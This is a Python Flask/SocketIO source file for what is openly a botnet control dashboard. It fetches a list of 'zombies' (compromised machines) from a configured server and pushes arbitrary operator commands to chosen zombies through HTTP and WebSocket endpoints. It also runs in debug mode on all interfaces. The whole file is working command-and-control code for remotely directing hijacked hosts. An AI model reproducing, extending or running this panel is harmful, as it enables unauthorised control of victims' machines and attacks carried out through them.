from flask import Flask, render_template, request, jsonify
from flask_socketio import SocketIO, emit
import configparser
import requests
import threading
import time

config = configparser.ConfigParser()
config.read('import.properties')

app = Flask(__name__)
socketio = SocketIO(app)
SERVER_URL = config['DEFAULT'].get('SERVER_URL')

# Dictionary to store zombie information
zombies = {}
zombies_lock = threading.Lock()  # Lock to handle concurrency


@app.route('/')
def dashboard():
    with zombies_lock:
        return render_template('dashboard.html', zombies=zombies, time=time)


@app.route('/command', methods=['POST'])
def send_command():
    data = request.get_json()
    zombie_ids = data.get("zombie_ids", [])
    command = data.get("command", "")

    responses = []
    for zombie_id in zombie_ids:
        if zombie_id in zombies:
            try:
                response = requests.post(
                    f"{SERVER_URL}/send_command/{zombie_id}",
                    json={"command": command},
                    timeout=5
                )
                if response.status_code == 200:
                    responses.append(f"Response from {zombie_id}: {response.json().get('status', 'Command executed')}")
                else:
                    responses.append(f"Error from {zombie_id}: {response.status_code}")
            except requests.ConnectionError:
                responses.append(f"Error: Could not reach the server for {zombie_id}.")
        else:
            responses.append(f"Error: Zombie {zombie_id} not found.")

    return jsonify({"responses": responses})


@socketio.on('send_command')
def handle_send_command(data):
    zombie_ids = data.get("zombie_ids", [])
    command = data.get("command", "")

    responses = {}
    for zombie_id in zombie_ids:
        if zombie_id in zombies:
            try:
                response = requests.post(
                    f"{SERVER_URL}/send_command/{zombie_id}",
                    json={"command": command},
                    timeout=5
                )
                if response.status_code == 200:
                    responses[zombie_id] = response.json().get("status", "Command executed")
                else:
                    responses[zombie_id] = f"Error: {response.status_code}"
            except requests.ConnectionError:
                responses[zombie_id] = "Error: Could not reach the server."
        else:
            responses[zombie_id] = "Zombie not found."

    emit('command_response', responses)


@socketio.on('connect')
def handle_connect():
    print("WebSocket client connected")


@socketio.on('disconnect')
def handle_disconnect():
    print("WebSocket client disconnected")


# Function to refresh zombies list periodically
def refresh_zombies():
    while True:
        try:
            response = requests.get(f"{SERVER_URL}/zombies", timeout=5)
            if response.status_code == 200:
                new_zombies = response.json()
                if isinstance(new_zombies, dict):
                    with zombies_lock:
                        zombies.clear()
                        zombies.update(new_zombies)
                    print("Zombies connectés:", zombies)
                else:
                    print("Données de zombies au format inattendu")
            else:
                print("Erreur lors de la récupération des zombies", response.status_code)
        except requests.ConnectionError:
            print("Erreur de connexion au serveur")
        time.sleep(10)


if __name__ == "__main__":
    threading.Thread(target=refresh_zombies, daemon=True).start()
    socketio.run(app, host="0.0.0.0", port=8501, debug=True, allow_unsafe_werkzeug=True)
